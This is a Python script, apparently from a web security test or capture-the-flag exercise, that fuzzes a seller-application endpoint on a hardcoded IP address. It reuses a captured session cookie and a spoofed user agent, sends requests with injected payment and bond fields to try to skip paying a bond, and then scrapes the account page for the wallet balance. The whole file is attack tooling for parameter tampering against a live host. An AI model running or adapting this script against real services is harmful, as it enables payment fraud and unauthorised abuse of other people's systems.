import json, urllib.request, urllib.error
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
def post(path,payload):
    r=urllib.request.Request(B+path, data=json.dumps(payload).encode(), headers={"User-Agent":UA,"Content-Type":"application/json","Cookie":"lsid="+lsid}, method="POST")
    try:
        with urllib.request.urlopen(r, timeout=40) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
    except Exception as e: return -1, str(e)
base={"store":"BondShape","profile":{"description":"x"}}
cases=[
 ("amount", {**base, "amount":750}),
 ("charge", {**base, "charge":750}),
 ("bond_amount", {**base, "bond_amount":750}),
 ("payment_amt", {**base, "amount":750, "bond":750, "pay":True, "payment_method":"wallet"}),
 ("payment_obj", {**base, "payment":{"method":"wallet","amount":750,"type":"bond"}}),
 ("bond_obj", {**base, "bond":{"amount":750,"paid":True}}),
 ("debit", {**base, "wallet_charge":750, "debit":750}),
 ("profile_bond", {"store":"BondShape","profile":{"description":"x","bond":750,"amount":750}}),
]
for name,payload in cases:
    st,b=post('/api/seller/apply', payload)
    print(name, "->", st, b[:140], flush=True)
print("wallet check:")
import re
r=urllib.request.Request(B+"/account", headers={"User-Agent":UA,"Cookie":"lsid="+lsid})
try:
    with urllib.request.urlopen(r, timeout=40) as resp:
        t=resp.read().decode(); m=re.search(r'id="wallet">\$(\d+)', t); print("wallet", m.group(1) if m else "?")
except Exception as e: print("wallet ERR", e)
